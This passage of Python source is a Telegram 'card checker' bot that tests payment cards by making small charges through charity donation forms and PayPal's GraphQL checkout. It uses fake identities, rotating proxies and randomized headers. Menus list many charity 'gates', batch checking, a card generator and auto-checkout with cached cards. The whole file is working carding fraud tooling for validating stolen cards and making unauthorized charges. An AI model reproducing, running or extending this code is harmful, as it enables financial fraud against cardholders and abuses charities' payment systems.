    # 3D Secure (original) indicators
    if any(keyword in result_lower for keyword in ["3d", "requires_action", "authentication", "pares", "enrollmentresponse"]):
        return "3D"
    
    # Default to 2D (no 3D)
    return "2D"

def create_card_button(card_input: str) -> InlineKeyboardMarkup:
    """Create a copy button for valid card format"""
    # Validate card format
    try:
        parts = card_input.split('|')
        if len(parts) == 4 and parts[0].isdigit() and len(parts[0]) >= 13:
            keyboard = [
                [InlineKeyboardButton("📋 Copy Card", callback_data=f"copy_{card_input}")]
            ]
            return InlineKeyboardMarkup(keyboard)
    except (ValueError, KeyError, AttributeError) as e:
        pass
    return None

def info_requests():
    """Initialize session with user agent, faker, and retry logic"""
    us = generate_user_agent()
    r = requests.Session()
    r.proxies = PROXY  # Set proxy for session
    r.verify = False  # Skip SSL verification for proxy
    
    # Add retry strategy for failed requests
    retry_strategy = Retry(
        total=2,
        backoff_factor=1,
        status_forcelist=[429, 500, 502, 503, 504]
    )
    adapter = HTTPAdapter(max_retries=retry_strategy)
    r.mount("http://", adapter)
    r.mount("https://", adapter)
    
    fake = Faker()
    return us, r, fake

def get_random_headers(user_agent):
    """Generate randomized headers for each request"""
    return {
        'User-Agent': user_agent,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': random.choice([
            'en-US,en;q=0.9',
            'en-GB,en;q=0.8',
            'en;q=0.7'
        ]),
        'Accept-Encoding': 'gzip, deflate, br',
        'DNT': '1',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Cache-Control': 'max-age=0'
    }

def var_response_msg(us, r):
    """Get form hash, form id, and prefix from donation page"""
    url = "https://www.brightercommunities.org/donate-form/"
    headers = get_random_headers(us)
    
    try:
        response = r.get(url, headers=headers, timeout=20)
        print(f"Response status code: {response.status_code}")
        
        hash_match = re.findall(r'(?<=name="give-form-hash" value=").*?(?=")', response.text)
        form_id_match = re.findall(r'(?<=name="give-form-id" value=").*?(?=")', response.text)
        prefix_match = re.findall(r'(?<=name="give-form-id-prefix" value=").*?(?=")', response.text)
        
        if not hash_match:
            print(f"{Z}[✗] Form hash not found{RESET}")
            return None, None, None
        if not form_id_match:
            print(f"{Z}[✗] Form ID not found{RESET}")
            return None, None, None
        if not prefix_match:
            print(f"{Z}[✗] Form prefix not found{RESET}")
            return None, None, None
            
        print(f"{F}[✓] Form data extracted successfully{RESET}")
        return hash_match[0], form_id_match[0], prefix_match[0]
    except Exception as e:
        print(f"{Z}[✗] Error getting form data: {e}{RESET}")
        return None, None, None

def requests_id(us, r, fake, hash_val, form_id, prefix):
    """Create PayPal order and get order ID"""
    url = "https://www.brightercommunities.org/wp-admin/admin-ajax.php?action=give_paypal_commerce_create_order"
    
    payload = {
        'give-form-id-prefix': prefix,
        'give-form-id': form_id,
        'give-form-minimum': '5.00',
        'give-form-hash': hash_val,
        'give-amount': '5.00',
        'give_first': fake.first_name(),
        'give_last': fake.last_name(),
        'give_email': fake.email()
    }
    
    headers = get_random_headers(us)
    headers['Content-Type'] = 'application/x-www-form-urlencoded'
    
    try:
        response = r.post(url, data=payload, headers=headers, timeout=20)
        response.raise_for_status()  # Raise exception for bad status codes
        
        data = response.json()
        order_id = data.get("data", {}).get("id")
        
        if not order_id:
            print(f"{Z}[✗] Order ID not found in response{RESET}")
            return None
        
        print(f"{F}[✓] Order created with ID: {order_id}{RESET}")
        return order_id
    except requests.exceptions.JSONDecodeError:
        print(f"{Z}[✗] Invalid JSON response from server{RESET}")
        return None
    except Exception as e:
        print(f"{Z}[✗] Error creating order: {e}{RESET}")
        return None

def info_cards(card_num):
    """Determine card type based on first digit"""
    card_types = {
        '3': 'JCB',
        '4': 'VISA',
        '5': 'MASTER_CARD',
        '6': 'DISCOVER'
    }
    return card_types.get(card_num[0], "Unknown")

def check_card(card_num, card_mon, card_yer, card_cvc, proxy=None):
    """Main function to check a card via PayPal
    
    Args:
        card_num: Card number
        card_mon: Card month
        card_yer: Card year
        card_cvc: Card CVC
        proxy: Optional proxy dict to override default PROXY setting
    """
    us, r, fake = info_requests()
    
    # Override proxy if provided
    if proxy is not None:
        r.proxies = proxy
    
    # Get form data
    hash_val, form_id, prefix = var_response_msg(us, r)
    if not hash_val:
        return "Error: Could not get form data", get_proxy_status_emoji()
    
    # Create order
    order_id = requests_id(us, r, fake, hash_val, form_id, prefix)
    if not order_id:
        return "Error: Could not create order", get_proxy_status_emoji()
    
    # Get card type
    info_card = info_cards(card_num)
    
    # PayPal GraphQL request
    url = "https://www.paypal.com/graphql?fetch_credit_form_submit="
    
    payload = {
        "query": """
        mutation payWithCard(
            $token: String!
            $card: CardInput
            $paymentToken: String
            $phoneNumber: String
            $firstName: String
            $lastName: String
            $shippingAddress: AddressInput
            $billingAddress: AddressInput
            $email: String
            $currencyConversionType: CheckoutCurrencyConversionType
            $installmentTerm: Int
            $identityDocument: IdentityDocumentInput
            $feeReferenceId: String
        ) {
            approveGuestPaymentWithCreditCard(
                token: $token
                card: $card
                paymentToken: $paymentToken
                phoneNumber: $phoneNumber
                firstName: $firstName
                lastName: $lastName
                email: $email
                shippingAddress: $shippingAddress
                billingAddress: $billingAddress
                currencyConversionType: $currencyConversionType
                installmentTerm: $installmentTerm
                identityDocument: $identityDocument
                feeReferenceId: $feeReferenceId
            ) {
                flags {
                    is3DSecureRequired
                }
                cart {
                    intent
                    cartId
                    buyer {
                        userId
                        auth {
                            accessToken
                        }
                    }
                    returnUrl {
                        href
                    }
                }
                paymentContingencies {
                    threeDomainSecure {
                        status
                        method
                        redirectUrl {
                            href
                        }
                        parameter
                    }
                }
            }
        }
        """,
        "variables": {
            "token": order_id,
            "card": {
                "cardNumber": card_num,
                "type": info_card,
                "expirationDate": f"{card_mon}/20{card_yer}",
                "postalCode": fake.zipcode(),
                "securityCode": card_cvc,
            },
            "phoneNumber": fake.phone_number(),
            "firstName": fake.first_name(),
            "lastName": fake.last_name(),
            "billingAddress": {
                "givenName": fake.first_name(),
                "familyName": fake.last_name(),
                "country": "US",
                "line1": fake.street_address(),
                "line2": "",
                "city": fake.city(),
                "state": fake.state_abbr(),
                "postalCode": fake.zipcode(),
            },
            "shippingAddress": {
                "givenName": fake.first_name(),
                "familyName": fake.last_name(),
                "country": "US",
                "line1": fake.street_address(),
                "line2": "",
                "city": fake.city(),
                "state": fake.state_abbr(),
                "postalCode": fake.zipcode(),
            },
            "email": fake.email(),
            "currencyConversionType": "PAYPAL"
        },
        "operationName": None
    }
    
    headers = get_random_headers(us)
    headers['Content-Type'] = 'application/json'
    
    try:
        response = r.post(url, data=json.dumps(payload), headers=headers, timeout=45)
        text_paypal = response.text
        
        # Update proxy status as live since request succeeded
        proxy_status["live"] = True
        proxy_status["checked"] = True
        
        # Parse response
        if "accessToken" in text_paypal or "cartId" in text_paypal:
            return "APPROVED ✅ Charged $5.00", get_proxy_status_emoji()
        elif "INVALID_SECURITY_CODE" in text_paypal:
            return "APPROVED ✅ CVV2 FAILURE (CCN Live)", get_proxy_status_emoji()
        elif "INVALID_BILLING_ADDRESS" in text_paypal:
            return "APPROVED ✅ INSUFFICIENT FUNDS (CCN Live)", get_proxy_status_emoji()
        elif "GRAPHQL_VALIDATION_FAILED" in text_paypal:
            return "DECLINED ❌ GRAPHQL VALIDATION FAILED", get_proxy_status_emoji()
        elif "EXISTING_ACCOUNT_RESTRICTED" in text_paypal:
            return "DECLINED ❌ EXISTING ACCOUNT RESTRICTED", get_proxy_status_emoji()
        elif "RISK_DISALLOWED" in text_paypal:
            return "DECLINED ❌ RISK DISALLOWED", get_proxy_status_emoji()
        elif "ISSUER_DATA_NOT_FOUND" in text_paypal:
            return "DECLINED ❌ ISSUER DATA NOT FOUND", get_proxy_status_emoji()
        elif "R_ERROR" in text_paypal:
            return "DECLINED ❌ CARD GENERIC ERROR", get_proxy_status_emoji()
        elif "ISSUER_DECLINE" in text_paypal:
            return "DECLINED ❌ ISSUER DECLINE", get_proxy_status_emoji()
        elif "EXPIRED_CARD" in text_paypal:
            return "DECLINED ❌ EXPIRED CARD", get_proxy_status_emoji()
        elif "LOGIN_ERROR" in text_paypal:
            return "DECLINED ❌ LOGIN ERROR", get_proxy_status_emoji()
        elif "VALIDATION_ERROR" in text_paypal:
            return "DECLINED ❌ VALIDATION ERROR", get_proxy_status_emoji()
        else:
            # Clean the response for display
            clean_response = text_paypal[:80].replace('<', '').replace('>', '').replace('&', '')
            return f"DECLINED ❌ {clean_response}", get_proxy_status_emoji()
            
    except requests.exceptions.Timeout:
        proxy_status["live"] = False
        proxy_status["checked"] = True
        return "Error: Request timed out", get_proxy_status_emoji()
    except requests.exceptions.ProxyError:
        proxy_status["live"] = False
        proxy_status["checked"] = True
        return "Error: Proxy connection failed", get_proxy_status_emoji()
    except Exception as e:
        proxy_status["checked"] = True
        error_msg = str(e)[:50].replace('<', '').replace('>', '').replace('&', '')
        return f"Error: {error_msg}", get_proxy_status_emoji()

# ============================================================================
# TIMEOUT GUARD & PROXY HEALTH CHECK FUNCTIONS
# ============================================================================

async def call_gateway_with_timeout(gateway_fn, *args, timeout=22, retry_on_timeout=True, **kwargs):
    """
    Call a gateway function with a timeout to prevent Telegram timeout.
    Auto-retries once on timeout with different proxy.
    Checks cache before calling gateway and caches declined/error results.
    
    Telegram API has a 30-second timeout for update processing.
    We use 22 seconds to leave buffer for Telegram overhead.
    
    Supports both sync and async gateway functions automatically.
    
    Args:
        gateway_fn: The gateway check function to call (sync or async)
        timeout: Maximum seconds to wait (default 22s)
        retry_on_timeout: If True, retry once on timeout (default True)
        *args, **kwargs: Arguments to pass to gateway function
    
    Returns:
        (result_string, proxy_live_bool) tuple
    """
    import inspect
    
    card_num = args[0] if args else None
    
    if card_num:
        card_hash = get_card_hash(card_num)
        cached = get_cached_result(card_hash)
        if cached:
            if isinstance(cached, dict) and 'result' in cached:
                return (cached['result'], True)
            return (cached, True)
    
    max_attempts = 2 if retry_on_timeout else 1
    
    for attempt in range(max_attempts):
        try:
            # Use different proxy on retry
            if attempt > 0:
                new_proxy = get_next_proxy_from_pool()
                if new_proxy and 'proxy' in kwargs:
                    kwargs['proxy'] = new_proxy
            
            # Check if the gateway function is async or sync
            if inspect.iscoroutinefunction(gateway_fn):
                # Async gateway - await directly with timeout
                result = await asyncio.wait_for(
                    gateway_fn(*args, **kwargs),
                    timeout=timeout
                )
            else:
                # Sync gateway - run in thread pool to avoid blocking async loop
                result = await asyncio.wait_for(
                    asyncio.to_thread(gateway_fn, *args, **kwargs),
                    timeout=timeout
                )
            
            if card_num and result:
                result_str = result[0] if isinstance(result, tuple) else str(result)
                result_type = classify_result(result_str)
                if result_type == 'declined':
                    cache_result(card_hash, result_str, ttl=300, result_type='declined')
                elif result_type == 'error':
                    cache_result(card_hash, result_str, ttl=60, result_type='error')
            
            return result
        except asyncio.TimeoutError:
            card_bin = args[0][:6] if args else "unknown"
            gateway_name = kwargs.get('gateway_name', gateway_fn.__name__)
            
            # If we have retries left, try again
            if attempt < max_attempts - 1:
                print(f"[RETRY] Timeout on {gateway_name}, retrying with different proxy...")
                continue
            
            # Final failure - log and return
            log_gateway_error(gateway_name, card_bin, 'timeout', f'Gateway exceeded {timeout}s timeout (after {max_attempts} attempts)')
            log_error_metric(gateway_name, 'timeout', card_bin)
            timeout_result = "TIMEOUT ⏱️ Gateway took too long (>22s)"
            if card_num:
                cache_result(card_hash, timeout_result, ttl=60, result_type='error')
            return (timeout_result, False)
        except Exception as e:
            # Gateway error (Issue 3: Log all exceptions)
            card_bin = args[0][:6] if args else "unknown"
            gateway_name = kwargs.get('gateway_name', gateway_fn.__name__)
            error_type = type(e).__name__
            error_msg = str(e)[:100]
            log_gateway_error(gateway_name, card_bin, error_type, error_msg)
            log_error_metric(gateway_name, error_type, card_bin)
            error_str = str(e)[:50]
            error_result = f"ERROR ❌ {error_str}"
            if card_num:
                cache_result(card_hash, error_result, ttl=60, result_type='error')
            return (error_result, False)
    
    return ("ERROR ❌ Gateway call failed", False)

def validate_proxy_before_request(proxy_url=None, timeout=5):
    """
    Test proxy connectivity before making gateway requests.
    Uses universal proxy manager with auto-reconnection.
    
    Args:
        proxy_url: Proxy URL to test (uses global proxy if None)
        timeout: Maximum seconds to wait for response
    
    Returns:
        bool: True if proxy is reachable, False otherwise
    """
    from gates.utilities import check_proxy_health, get_proxy, get_proxy_status, mark_proxy_failure
    
    if proxy_url is None:
        # Use universal proxy manager with auto-reconnection
        proxy_dict = get_proxy(force_check=True)
        status = get_proxy_status()
        
        if status['is_alive']:
            proxy_status["live"] = True
            proxy_status["checked"] = True
            proxy_status["ip"] = status.get('last_ip', 'Unknown')
            return True
        else:
            # Proxy dead - try to reconnect
            print(f"{ORANGE}[!] Proxy appears dead, attempting reconnection...{RESET}")
            is_alive, ip = check_proxy_health(proxy_dict, timeout=timeout)
            
            if is_alive:
                proxy_status["live"] = True
                proxy_status["checked"] = True
                proxy_status["ip"] = ip
                print(f"{F}[✓] Proxy reconnected - IP: {ip}{RESET}")
                return True
            else:
                mark_proxy_failure()
                proxy_status["live"] = False
                proxy_status["checked"] = True
                print(f"{Z}[✗] Proxy reconnection failed{RESET}")
                return False
    
    # Custom proxy URL provided
    if not proxy_url or proxy_url == {}:
        return True
    
    try:
        is_healthy, ip = check_proxy_health(proxy_url, timeout=timeout)
        proxy_status["live"] = is_healthy
        proxy_status["checked"] = True
        if is_healthy:
            proxy_status["ip"] = ip
        return is_healthy
    except Exception:
        proxy_status["live"] = False
        proxy_status["checked"] = True
        return False

# Telegram Bot Handlers

# Global error handler
async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Log errors and handle gracefully"""
    import traceback
    from datetime import datetime
    
    # Log to file
    error_log_path = "logs/bot_errors.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    error_msg = f"\n{'='*80}\n[{timestamp}] ERROR CAUGHT\n{'='*80}\n"
    
    # Add context information
    if update and hasattr(update, 'effective_user') and update.effective_user:
        error_msg += f"User ID: {update.effective_user.id}\n"
    
    if update and hasattr(update, 'effective_chat') and update.effective_chat:
        error_msg += f"Chat ID: {update.effective_chat.id}\n"
    
    if update and hasattr(update, 'message') and update.message:
        error_msg += f"Command: {update.message.text}\n"
    
    error_msg += "\n"
    
    if isinstance(context.error, telegram.error.Forbidden):
        # Bot was kicked/blocked - don't crash
        error_msg += f"Bot access denied: {context.error}\n"
        if update and hasattr(update, 'effective_chat'):
            error_msg += f"Chat ID: {update.effective_chat.id}\n"
        print(f"{Z}[!] Bot was kicked/blocked from a chat. Continuing...{RESET}")
    elif isinstance(context.error, telegram.error.NetworkError):
        error_msg += f"Network error: {context.error}\n"
        print(f"{ORANGE}[!] Network error occurred. Retrying...{RESET}")
    else:
        # Log full traceback for other errors
        error_msg += f"Exception: {context.error}\n"
        error_msg += f"Update: {update}\n"
        error_msg += "\nTraceback:\n"
        error_msg += ''.join(traceback.format_exception(None, context.error, context.error.__traceback__))
        print(f"{Z}[!] ERROR: {context.error}{RESET}")
    
    error_msg += f"{'='*80}\n"
    
    # Write to error log
    with open(error_log_path, 'a', encoding='utf-8') as f:
        f.write(error_msg)
    
    # Try to notify user if possible
    if update and hasattr(update, 'effective_message') and update.effective_message:
        try:
            await update.effective_message.reply_text(
                "⚠️ An error occurred. Please try again or contact support.",
                parse_mode=None
            )
        except Exception:
            pass  # Silently fail if we can't send the message

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    try:
        # Check proxy status on start
        check_proxy()
        
        proxy_status_text = "🟢 Alive" if proxy_status["live"] else "🔴 Dead"
        
        msg = f"""<b>Hi! My name's Mady</b>

A <b>Multi-Auth, Multi-Charge bot</b> for card verification.

<b>Proxy:</b> {proxy_status_text}

Type <code>/menu</code> to see what I can do!

<i>Built by @MissNullMe</i>"""
        await update.message.reply_text(msg, parse_mode='HTML')
    except telegram.error.Forbidden:
        # Bot was kicked/blocked - log and continue
        print(f"{ORANGE}[!] Cannot send /start message - bot was blocked/kicked{RESET}")
    except Exception as e:
        print(f"{Z}[!] Error in start command: {e}{RESET}")
        raise  # Let error_handler catch it

async def cmds_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /cmds command - Show full command list"""
    try:
        cmds_msg = """<b>🎯 QUICK COMMANDS:</b>
/menu - Show tab menu
/cmds - Show this list
/proxy - Proxy status
/metrics - Analytics
/cg - ChatGPT AI

<b>═══════════════════════════════════</b>

<b>🔄 ALL GATES (Parallel Check):</b>
🟣 <code>/aa</code> - All Auth Gates
🟣 <code>/ac</code> - All Charge Gates

<b>🔐 AUTH ($0.00):</b>
🟢 <code>/amex</code> - Amex Auth (15-digit, 4-CVV)
🟢 <code>/b3</code> - Braintree Auth
🟢 <code>/sa</code> - Stripe Auth
🟢 <code>/sc2</code> - Stripe Charity
🟢 <code>/sn</code> - Shopify Auth
🟢 <code>/wsb</code> - WooCommerce Auth
🟢 <code>/btma</code> - BT Multi Auth ⭐
🟢 <code>/sma</code> - Stripe Multi Auth ⭐

<b>💰 CHARGE:</b>
🟢 <code>/lc5</code> - Lions Club $5.00
🟢 <code>/ppc</code> - PayPal $5.00
🟢 <code>/wsc1</code> - WooStripe $1.00
🟢 <code>/wsc5</code> - WooStripe $5.00
🟢 <code>/aclu</code> - ACLU $1.00 ⭐
🟢 <code>/habitat</code> - Habitat $1.00 ⭐
🟢 <code>/kiva</code> - Kiva $1.00 ⭐
🟢 <code>/archive</code> - Archive $1.00 ⭐
🟢 <code>/wwf</code> - WWF $1.00 ⭐
🟢 <code>/chop</code> - CHOP $1.00 ⭐
🟢 <code>/pbs</code> - PBS $1.00 ⭐

<b>🤖 AI:</b>
🟣 <code>/bb</code> - Blackbox AI
🟣 <code>/cg</code> - ChatGPT

<b>═══════════════════════════════════</b>
<b>📝 FORMAT:</b> <code>CARD|MM|YY|CVV</code>
<b>📦 BATCH:</b> Paste up to 25 cards on new lines"""
        await update.message.reply_text(cmds_msg, parse_mode='HTML')
    except Exception as e:
        print(f"{Z}[!] Error in cmds command: {e}{RESET}")

async def menu_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /menu command - Show organized dashboard using menu builders"""
    msg, reply_markup = build_main_menu()
    await update.message.reply_text(msg, reply_markup=reply_markup, parse_mode='HTML')

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle menu button clicks and card copy actions"""
    query = update.callback_query
    await query.answer()
    
    category = query.data
    
    # Handle card copy button
    if category.startswith("copy_"):
        card_input = category.replace("copy_", "")
        await query.answer(f"Card copied: {card_input}", show_alert=True)
        return
    
    # Handle main menu navigation using builders
    if category == "back_main":
        msg, reply_markup = build_main_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_single":
        msg, reply_markup = build_single_card_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "single_auth":
        msg, reply_markup = build_auth_gates_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "single_charge":
        msg, reply_markup = build_charge_gates_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_mass":
        msg, reply_markup = build_mass_check_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_tools":
        msg, reply_markup = build_tools_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_settings":
        msg, reply_markup = build_settings_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_scanners":
        msg, reply_markup = build_scanners_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    if category == "cat_paired":
        msg, reply_markup = build_paired_gates_menu()
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
        return
    
    # Fallback to old logic for unhandled categories
    if category == "cat_single_old":
        keyboard = [
            [
                InlineKeyboardButton("� ALL AUTH GATES", callback_data="all_auth"),
                InlineKeyboardButton("💰 ALL CHARGE", callback_data="all_charge"),
            ],
            [
                InlineKeyboardButton("🔐 AUTH ONLY", callback_data="single_auth"),
                InlineKeyboardButton("💳 CHARGE ONLY", callback_data="single_charge"),
            ],
            [
                InlineKeyboardButton("🔙 BACK", callback_data="back_main"),
            ]
        ]
        msg = """<b>💳 SINGLE CARD CHECK</b>

<i>Test one card against multiple gateways</i>

<b>Select Testing Category:</b>"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "single_auth":
        msg = """<b>🔐 AUTH GATES ($0 Tests)</b>

<i>Zero-charge verification gates - Real payment processor responses</i>

<b>✅ WORKING GATES:</b>

/sn    - Shopify Nano (4-5s, database stores)
/sa    - Stripe Auth (20s, browser-based)
/b3    - Braintree 3D Auth (10s)

<b>❌ BROKEN (Do Not Use):</b>
<s>/sc2</s> - All merchants down
<s>/wsb</s> - Store no longer exposes Stripe PK
<s>/amex</s> - Not available

<b>Format:</b> /gateway CARD|MM|YY|CVV

<b>Example:</b> /sn 4532111111111111|12|25|123

<b>✨ Fastest: /sn (Shopify Nano) - 4-5s response</b>"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_single")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "all_auth":
        msg = """<b>🔐 ALL AUTH GATES (Parallel)</b>

<i>Test 1 card against all WORKING auth gates simultaneously</i>

<b>Commands:</b>
/allauth CARD|MM|YY|CVV
/aa CARD|MM|YY|CVV

<b>Example:</b>
/aa 4532111111111111|12|25|123

<b>Working Gates (3):</b>
✓ Shopify Nano    ✓ Stripe Auth     ✓ Braintree 3D

<b>❌ Removed (broken):</b>
Lions Club, Pariyatti, AdEspresso, Stripe 20

<b>Response:</b> Shows ✅/❌ for each gate + CVV & CCN status"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_single")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "all_charge":
        msg = """<b>💰 ALL CHARGE GATES (Parallel)</b>

<i>Test 1 card against all WORKING charge gates simultaneously</i>

<b>Commands:</b>
/allcharge CARD|MM|YY|CVV
/ac CARD|MM|YY|CVV

<b>Example:</b>
/ac 4532111111111111|12|25|123

<b>Working Gates (3):</b>
✓ Bell Alliance $5 CAD    ✓ PayPal Charge    ✓ PayPal Donate

<b>❌ Removed (broken):</b>
Stripe Charge/Charity (merchants down)

<b>Response:</b> Shows ✅ LIVE or ❌ DEAD + Amount charged"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_single")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "single_charge":
        msg = f"""<b>💰 CHARGE GATES</b>

<b>✅ WORKING GATES:</b>

🟢 <code>/bac</code> - Bell Alliance $5.00 CAD
└─ <code>/bac CARD|MM|YY|CVV</code> (Braintree)

🟢 <code>/ppc</code> - PayPal Charge
└─ <code>/ppc CARD|MM|YY|CVV</code>

🟢 <code>/ppd</code> - PayPal Donate  
└─ <code>/ppd CARD|MM|YY|CVV</code>

🟢 <code>/shc</code> - Shopify Charge
└─ <code>/shc CARD|MM|YY|CVV</code>

<b>❌ BROKEN (Don't Use):</b>
<s>/skc</s> - Stripe Charge (merchants down)
<s>/lc5</s> - Stripe Charity (merchants down)
<s>/ccn</s> - Stripe $20 (API incompatible)
<s>/wsc1</s>, <s>/wsc5</s> - WooCommerce (stores changed)

"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_single")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_batch":
        keyboard = [
            [
                InlineKeyboardButton("🔐 Auth Batch", callback_data="batch_auth"),
                InlineKeyboardButton("💰 Charge Batch", callback_data="batch_charge"),
            ],
            [
                InlineKeyboardButton("🔙 BACK", callback_data="back_main"),
            ]
        ]
        msg = """<b>📦 BATCH CHECK</b>

1️⃣ Upload a .txt file (one card per line)
2️⃣ Select a gateway below
3️⃣ Reply to file with chosen command

Select gateway category:"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "batch_auth":
        msg = """<b>🔐 AUTH BATCH ($0.00)</b>

<b>✅ WORKING:</b>
🟢 <code>/msn</code> - Shopify Nano Auth (fastest)
└─ Reply to file with <code>/msn</code>

🟢 <code>/mb3</code> - Braintree Auth
└─ Reply to file with <code>/mb3</code>

<b>❌ BROKEN (Don't Use):</b>
<s>/mpa</s> - Stripe Auth (browser-based, too slow for batch)
<s>/msc2</s> - Stripe Charity (merchants down)
<s>/mwsb</s> - WooCommerce (stores changed)"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_batch")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "batch_charge":
        msg = """<b>💰 CHARGE BATCH</b>

<b>✅ WORKING:</b>
🟢 <code>/mppc</code> - PayPal Charge
└─ Reply to file with <code>/mppc</code>

🟢 <code>/mbac</code> - Bell Alliance $5 CAD
└─ Reply to file with <code>/mbac</code>

🟢 <code>/mshc</code> - Shopify Charge
└─ Reply to file with <code>/mshc</code>

<b>❌ BROKEN (Don't Use):</b>
<s>/mlions</s> - Stripe Charity (merchants down)
<s>/mskc</s> - Stripe Charge (merchants down)
<s>/mwsc1</s>, <s>/mwsc5</s> - WooCommerce (stores changed)"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="cat_batch")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_paired":
        paypal_amt = GATEWAY_AMOUNTS.get('paypal_charge', 5.00)
        shopify_amt = GATEWAY_AMOUNTS.get('shopify_nano', 0.00)
        
        msg = f"""<b>🔗 PAIRED CHECK (Working)</b>

Check one file against two gateways simultaneously!

<b>✅ Shopify + PayPal</b> <code>/paired_sp</code>
├─ Shopify Auth: ${shopify_amt:.2f} (no proxy)
├─ PayPal Charge: ${paypal_amt:.2f} (with proxy)
├─ Combined: Auth + Charge verification
└─ Command: <code>/paired_sp</code> → upload file

<b>═══════════════════════════════════</b>
<i>Other paired combinations are unavailable
because Stripe/Braintree gates are blocked.</i>

<i>💡 Tip: Both gateways run concurrently for faster results</i>"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_tools":
        msg = """<b>🔧 TOOLS</b>

<b>GENERATORS</b>
<code>/gen</code> - Card Generator
<code>/fake</code> - Fake Identity

<b>AUTO CHECKOUT</b>
<code>/autoco</code> - Try cached cards on store
<code>/cards</code> - List cached cards
<code>/addcard</code> - Add card to cache
<code>/delcard</code> - Remove cached card

<b>SHOPIFY STORES</b>
<code>/addstores</code> - Bulk add (file/list)
<code>/stores</code> - List cached stores
<code>/scanstores</code> - Scan ALL pending
<code>/shof</code> - Fast check (cached)

<b>LOOKUPS</b>
<code>/vbv</code> - 3DS/VBV Lookup
<code>/sk</code> - SK Key Validator"""
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_settings":
        proxy_emoji = "🟢" if proxy_status["live"] else "🔴"
        keyboard = [
            [InlineKeyboardButton("📡 Check Proxy", callback_data="set_proxy"),
             InlineKeyboardButton("📊 View Metrics", callback_data="set_metrics")],
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
        msg = f"""<b>⚙️ SETTINGS</b>

<b>System Status:</b>
└─ Proxy: {proxy_emoji} {'ALIVE' if proxy_status["live"] else 'DEAD'}

Select an option:"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_metrics":
        summary = get_summary()
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
        msg = f"""<b>📊 METRICS</b>

<pre>{summary}</pre>"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_ai":
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
        msg = """<b>🤖 AI ASSISTANTS</b>

<b>Blackbox AI</b>
<code>/bb</code> - Ask Blackbox AI anything
└─ <code>/bb How do I fix this error?</code>
└─ <code>/bb Write a Python script for...</code>

<b>ChatGPT</b>
<code>/cg</code> - Ask ChatGPT anything
└─ <code>/cg What is the capital of France?</code>
└─ <code>/cg Explain how Stripe payments work</code>

<b>Usage:</b>
Just type the command followed by your question!"""
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(msg, reply_markup=reply_markup, parse_mode='HTML')
    
    elif category == "cat_help":
        keyboard = [
            [InlineKeyboardButton("🔙 BACK", callback_data="back_main")],
        ]
